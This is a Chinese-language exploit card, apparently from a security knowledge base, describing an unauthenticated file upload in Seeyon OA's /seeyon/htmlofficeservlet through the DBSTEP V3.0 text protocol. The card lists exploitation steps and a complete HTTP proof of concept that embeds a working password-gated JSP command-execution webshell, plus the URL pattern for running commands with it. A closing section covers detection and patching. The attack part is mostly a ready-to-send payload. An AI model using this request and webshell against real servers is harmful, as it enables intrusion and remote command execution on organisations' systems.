---
id: web-java-component-seeyon-htmlofficeservlet-dbstep-upload-jsp-webshell
title: 致远OA /seeyon/htmlofficeservlet DBSTEP V3.0 协议上传：首行长度头 + 键值行后直接尾随 JSP 代码，落盘 WebShell
type: scenario
domain: web
path: web/java/component
technique: seeyon-htmlofficeservlet-dbstep-protocol-jsp-upload
tags:
- java
- seeyon
- oa
- file-upload
- webshell
- dbstep
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1295
  verified_at: '2026-12-15T07:36:06+08:00'
  notes: 已对照 content.md 与 img/04.png（Burp 请求截图，放大核对字段逐字）核查：POST /seeyon/htmlofficeservlet、首行 DBSTEP V3.0 386 0 666 DBSTEP=OKML1K1V、OPTION/currentUserId/CREATEDATE/RECORDID/originalFileId/originalCreateDate/FILENAME/needReadFile/originalCreateDate=...iz=66/CLIENTIP 各键值行与尾随 JSP（excuteCmd + pwd=asasd3344 门控输出 :-)）均与截图一致；验证时按放大截图修正了 PoC 中 FILENAME 前缀转写错误（qfTdqTdqfdTdvax → qfTdqfTdqfTdVax）。边界：原文仅该请求截图，无响应/落盘路径/访问回显佐证，confidence=medium 合理。dedup verdict=new，同库无 htmlofficeservlet DBSTEP 上传卡；三条 [[...]] 关联卡均存在且 verified。无比赛名，无 sources 字段，domain=web 与 path 首段一致。
url: /docs/web/java/component/web-java-component-seeyon-htmlofficeservlet-dbstep-upload-jsp-webshell/
draft: false
kb_aliases:
- 致远OA htmlofficeservlet 上传
- DBSTEP V3.0 上传 JSP
- htmlofficeservlet webshell
- DBSTEP=OKML1K1V
- 致远OA htmlofficeservlet getshell
- seeyon htmlofficeservlet
---

## 一句话结论

致远 OA 的 `/seeyon/htmlofficeservlet` 处理 `DBSTEP V3.0` 文本协议正文：首行 `DBSTEP V3.0 386 0 666 DBSTEP=OKML1K1V` 声明协议版本与长度字段，随后逐行是 `OPTION`、`currentUserId`、`CREATEDATE`、`RECORDID`、`originalFileId`、`originalCreateDate`、`FILENAME`、`needReadFile`、`CLIENTIP` 等 `KEY=value` 字段，尾部直接拼接完整 JSP 源码（截图中的示例为带 `pwd` 门控的命令执行马）。servlet 解析该协议后把尾随正文当作文件内容落盘，攻击者随后访问落盘 JSP 并带 `pwd`/`cmd` 参数即可执行命令。

## 原理

- **接口与协议**：`htmlofficeservlet` 是致远 OA 用于 Office 公文/文档转换的 servlet；上传正文不是常规 multipart，而是 DBSTEP V3.0 文本协议：第一行 `DBSTEP V3.0 <n1> <n2> <n3> DBSTEP=<token>`（截图为 `DBSTEP V3.0 386 0 666 DBSTEP=OKML1K1V`），之后整行依次为 `OPTION=…`、`currentUserId=…`、`CREATEDATE=…`、`RECORDID=…`、`originalFileId=…`、`originalCreateDate=…`、`FILENAME=…`、`needReadFile=…`、`originalCreateDate=…iz=66`、`CLIENTIP=…` 等字段，紧接着（无分隔）就是文件正文——本例为完整 JSP 源代码。
- **为什么能写 webshell**：servlet 把正文尾部按协议当成"待保存文件数据"写入服务器磁盘（上传/临时目录），文件名由 `FILENAME` 等字段与协议解析结果决定；对写入内容与扩展名不做 JSP 拦截，写入的 `.jsp` 被 Web 容器按 JSP 解析执行，形成任意文件上传 → RCE。
- **示例马的门控**：截图里的 JSP 定义 `excuteCmd(String c)` 用 `Runtime.getRuntime().exec(c)` 读进程输出；仅当 `request.getParameter("pwd")` 等于 `asasd3344` 且 `cmd` 非空时输出 `<pre>命令结果</pre>`，否则输出 `:-)`——非预期访问看起来像普通页面，避免被扫描器或他人直接接管。
- **边界**：原文仅给出该 Burp 请求截图（没有响应、落盘路径与访问回显）。首行三个数字字段与正文长度/协议解析相关，改动 JSP 大小时需按协议语义同步调整；具体落盘目录与文件名规则依版本而定，因此 confidence 设为 medium。

## 触发条件

- 目标为部署致远 OA 且含 `/seeyon/htmlofficeservlet` 接口的版本，接口未加鉴权/未打补丁。
- 攻击者可向该 URL 发送 POST 请求，正文按 DBSTEP V3.0 协议构造（首行长度头 + 键值行 + 文件正文）。
- 服务器落盘目录可写且位于 Web 可访问路径（或可推测路径），JSP 引擎可执行写入的文件。
- 首行数字字段与尾随 JSP 正文长度匹配（长度变化时需重新计算）。

## 利用步骤

1. 准备 JSP 木马（可直接用截图中的 `pwd` 门控命令马，或替换为自己的文件管理/命令马）。
2. 用 Burp 构造 `POST /seeyon/htmlofficeservlet`：正文首行为 `DBSTEP V3.0 386 0 666 DBSTEP=OKML1K1V`，随后是 `OPTION`/`currentUserId`/`CREATEDATE`/`RECORDID`/`originalFileId`/`originalCreateDate`/`FILENAME`/`needReadFile`/`CLIENTIP` 等键值行，紧接着 JSP 源码；JSP 大小变化时同步调整首行数字段。
3. 发送请求，按目标版本对应的落盘规则得到写入的 JSP 路径并访问（如上传目录下对应 `.jsp`）。
4. 带参数访问验证：`http://target/<落盘路径>.jsp?pwd=asasd3344&cmd=whoami`，响应 `<pre>…</pre>` 为命令输出。

## PoC

```http
POST /seeyon/htmlofficeservlet HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded

DBSTEP V3.0 386 0 666 DBSTEP=OKML1K1V
OPTION=S3WYOSWLBSGr
currentUserId=zUCTwigsziCAPLesw4gsw4oEwV66
CREATEDATE=wUghPB3szB3Xwg66
RECORDID=qLSGw4SXzLeGw4V3wUw3zUoXwid6
originalFileId=wV66
originalCreateDate=wUghPB3szB3Xwg66
FILENAME=qfTdqfTdqfTdVaxJeAJQBRl3dExQyYOdNAlfeaxsdGhiyYlTcATdN1liN4KXwiVGzfT2dEg6
needReadFile=yRWZdAS6
originalCreateDate=wLSGP4oEzLKAz4=iz=66
CLIENTIP=wUKTqUK3wfuAwXuiPV66
<%@ page language="java" import="java.util.*,java.io.*" pageEncoding="UTF-8"%><%!public static String excuteCmd(String c) {StringBuilder line = new StringBuilder();try {Process pro = Runtime.getRuntime().exec(c);BufferedReader buf = new BufferedReader(new InputStreamReader(pro.getInputStream()));String temp = null;while ((temp = buf.readLine()) != null) {line.append(temp+"\n");}buf.close();} catch (Exception e) {line.append(e.getMessage());}return line.toString();}%><%if("asasd3344".equals(request.getParameter("pwd"))&&!"".equals(request.getParameter("cmd"))){out.println("<pre>"+excuteCmd(request.getParameter("cmd")) + "</pre>");}else{out.println(":-)");}%>
```

## 变体与关联

- **同协议不同产品**：[[web-generic-file-upload-iweboffice-dbstep-custom-protocol-waf-bypass]] —— iweboffice 的 `/iweboffice/OfficeServer.jsp` 也用 `DBSTEP V3.0` 文本协议上传 JSP，落盘名经 `FILETYPE` 变种 base64 指定并可 `../` 路径穿越；本卡是致远 OA 的 `htmlofficeservlet` 端点，字段集合与用途不同。
- **同产品另一接口**：[[web-java-component-seeyon-officeservlet-imsgserver2000-file-read]] —— `/seeyon/officeservlet` 的 `iMsgServer2000` 包协议任意文件读取（读取方向，不是上传）。
- **协议解析近似**：[[web-generic-file-upload-nonstandard-filename-header-line-parser]] 等非标准文件名头解析类卡。
- 边界：不同 OA 版本的接口路径、字段名与长度算法可能不同；目标若禁写 JSP 或上传目录不可执行，则本链失效。

## 检测与防御

- 升级/打补丁：按厂商通告修复致远 OA，禁用或对 `htmlofficeservlet` 做鉴权与路径限制。
- WAF 规则：拦截 POST 正文以 `DBSTEP V3.0` 开头且含 `<%` / JSP 关键字的请求；对 `/seeyon/htmlofficeservlet` 的非正常文档请求告警。
- 文件与日志：监控上传目录新增 `.jsp` 文件；把对 `htmlofficeservlet` 的 POST 与该主机随后新 JSP 文件的访问关联起来告警。
- 主机侧：webshell 特征检测（`Runtime.exec`、`getParameter("pwd")` 门控输出 `:-)` 等）。
